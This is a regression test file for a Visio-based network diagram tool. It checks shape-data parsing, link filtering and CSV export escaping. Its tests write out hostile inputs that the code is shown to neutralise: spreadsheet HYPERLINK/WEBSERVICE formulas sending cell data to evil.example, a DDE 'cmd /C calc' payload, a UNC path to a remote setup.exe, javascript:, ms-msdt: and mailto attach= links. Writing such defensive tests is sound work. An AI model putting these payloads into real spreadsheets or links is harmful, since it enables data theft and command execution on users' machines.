/** Regression tests for the Visio data-correctness and link-safety fixes (f06, f16, f05 camera views). */
import { strict as assert } from 'node:assert';
import { createRequire } from 'node:module';
import { describe, it } from 'node:test';
import { dataRow, shapeDataValue } from '../src/lib/visio/vssx';

/** A Shape Data row as the DOM gives it (only what dataRow reads). */
const fakeRow = (n: string, cells: Record<string, Record<string, string>>) => ({
  getAttribute: (a: string) => (a === 'N' ? n : null),
  children: Object.entries(cells).map(([name, attrs]) => ({ localName: 'Cell', getAttribute: (a: string) => (a === 'N' ? name : attrs[a] ?? null) })),
}) as unknown as Element;
import { visioShapeName } from '../src/lib/visio/vsdxImport';
import { visioLinks } from '../src/lib/visio/vsdxExport';
import { CAMERA_FIELDS, cameraViewFromRows, cameraViewRows } from '../src/lib/visio/vsdxWriter';
import { cleanCameraView } from '../src/lib/cameraView';
import { safeMailto } from '../src/lib/links';
import { itGlueCsv } from '../src/lib/itglue';

const files = createRequire(import.meta.url)('../electron/files.cjs') as { externalUrl: (u: unknown) => string | null };

describe('Visio Shape Data that was never filled in', () => {
  it('reads V=0 with F="No Formula" as empty, keeps real values and a typed 0', () => {
    assert.equal(shapeDataValue({ v: '0', f: 'No Formula', u: null, type: null }), null, 'unfilled row of a Visio network master');
    assert.equal(shapeDataValue({ v: '0', f: 'No Formula', u: null, type: '2' }), null);
    assert.equal(shapeDataValue({ v: '', f: null, u: 'STR', type: '0' }), null);
    assert.equal(shapeDataValue({ v: null, f: null, u: null, type: null }), null);
    assert.equal(shapeDataValue({ v: '10.0.0.1', f: null, u: 'STR', type: '0' }), '10.0.0.1');
    assert.equal(shapeDataValue({ v: '0', f: null, u: 'STR', type: '0' }), '0', 'a 0 typed as text is kept');
    assert.equal(shapeDataValue({ v: '0', f: null, u: null, type: '2' }), '0', 'a number field set to 0 is kept');
    assert.equal(shapeDataValue({ v: '0', f: 'Width*0', u: null, type: '2' }), '0', 'a formula result of 0 is kept');
  });

  it('marks hidden rows (Invisible=1: ShapeClass, ShapeType) so they never become device fields', () => {
    const hidden = dataRow(fakeRow('ShapeClass', { Value: { V: 'Equipment', U: 'STR' }, Invisible: { V: '1' } }));
    assert.equal(hidden.invisible, true);
    assert.equal(hidden.key, 'ShapeClass');
    const shown = dataRow(fakeRow('IPAddress', { Value: { V: '0', F: 'No Formula' }, Label: { V: 'IP Address' }, Invisible: { V: '0' } }));
    assert.equal(shown.invisible, false);
    assert.equal(shown.key, 'IP Address');
    assert.equal(shapeDataValue(shown), null, 'the unfilled IP is not "0"');
  });

  it('names a text-less shape after its master, not Visio\'s "Terminal.201"', () => {
    assert.equal(visioShapeName('Terminal.201', 'Terminal'), 'Terminal');
    assert.equal(visioShapeName('Ethernet.25', undefined), 'Ethernet');
    assert.equal(visioShapeName('Core switch', 'Switch'), 'Core switch', 'a name the user gave is kept');
    assert.equal(visioShapeName('', 'Server'), 'Server');
  });
});

describe('Camera views through .vsdx', () => {
  it('writes direction / angle / range as Shape Data and reads them back', () => {
    const rows = cameraViewRows({ direction: 45, angle: 60, range: 20, unit: 'ft' });
    assert.deepEqual(rows, [[CAMERA_FIELDS.direction, '45'], [CAMERA_FIELDS.angle, '60'], [CAMERA_FIELDS.range, '20'], [CAMERA_FIELDS.unit, 'ft']]);
    const back = cleanCameraView(cameraViewFromRows(Object.fromEntries(rows)));
    assert.deepEqual(back, { direction: 45, angle: 60, range: 20, unit: 'ft' });
    assert.deepEqual(cameraViewRows(undefined), []);
    assert.equal(cameraViewFromRows({ Name: 'Cam 1' }), undefined, 'no camera fields: no view');
  });
});

describe('Visio export links', () => {
  it('keeps only web, mail and page links, as the web page export does', () => {
    const pages = [{ id: 'p2', name: 'Floor 2' }];
    const out = visioLinks([
      { address: 'file:///C:/Windows/System32/calc.exe' },
      { address: '\\\\evil.example\\share\\setup.exe' },
      { address: 'javascript:alert(1)' },
      { label: 'Web', address: 'https://fw01.example/admin' },
      { address: '192.168.1.1' },
      { address: 'mailto:help@example.com?subject=Hi&attach=C:\\x' },
      { address: 'page:p2' },
      { address: 'page:gone' },
    ], pages);
    assert.deepEqual(out, [
      { label: 'Web', address: 'https://fw01.example/admin' },
      { label: undefined, address: 'https://192.168.1.1' },
      { label: undefined, address: 'mailto:help@example.com?subject=Hi' },
      { label: undefined, subAddress: 'Floor 2' },
    ]);
  });

  it('mail links keep only subject and body', () => {
    assert.equal(safeMailto('mailto:a@b.c?attach=C:\\x'), 'mailto:a@b.c');
    assert.equal(safeMailto('mailto:a@b.c?subject=x&body=y&bcc=z'), 'mailto:a@b.c?subject=x&body=y');
    assert.equal(safeMailto('file:///x'), null);
  });
});

describe('Desktop app: links opened outside', () => {
  it('opens only web and mail links, and drops a mail link\'s attach=', () => {
    assert.equal(files.externalUrl('mailto:a@b.c?attach=C:\\x'), 'mailto:a@b.c');
    assert.equal(files.externalUrl('mailto:a@b.c?subject=Hi&cc=x@y.z'), 'mailto:a@b.c?subject=Hi');
    assert.equal(files.externalUrl('mailto:a@b.c'), 'mailto:a@b.c');
    assert.equal(files.externalUrl('https://example.com/a?b=1'), 'https://example.com/a?b=1');
    assert.equal(files.externalUrl('file:///C:/x.exe'), null);
    assert.equal(files.externalUrl('ms-msdt:/id'), null);
    assert.equal(files.externalUrl('not a url'), null);
  });
});

describe('IT Glue CSV formula guard', () => {
  const one = (header: string, v: string) => itGlueCsv([header], [[v]]).split('\r\n')[1];
  it('marks a bullet that hides a function call', () => {
    assert.equal(one('notes', '- HYPERLINK("http://evil.example/?"&B2,"Click")'), '"\'- HYPERLINK(""http://evil.example/?""&B2,""Click"")"');
    assert.equal(one('notes', '- WEBSERVICE("http://evil.example/"&B2)'), '"\'- WEBSERVICE(""http://evil.example/""&B2)"');
    assert.equal(one('notes', '- check the UPS'), '- check the UPS', 'a plain bullet stays as typed');
  });
  it('marks an organization starting with - or + that could run something', () => {
    assert.equal(one('organization', "-cmd|' /C calc'!A0"), "'-cmd|' /C calc'!A0");
    assert.equal(one('organization', '+HYPERLINK("http://e/","x")'), '"\'+HYPERLINK(""http://e/"",""x"")"');
    assert.equal(one('organization', '+Plus Dental'), '+Plus Dental', 'a real name stays as typed');
  });
});
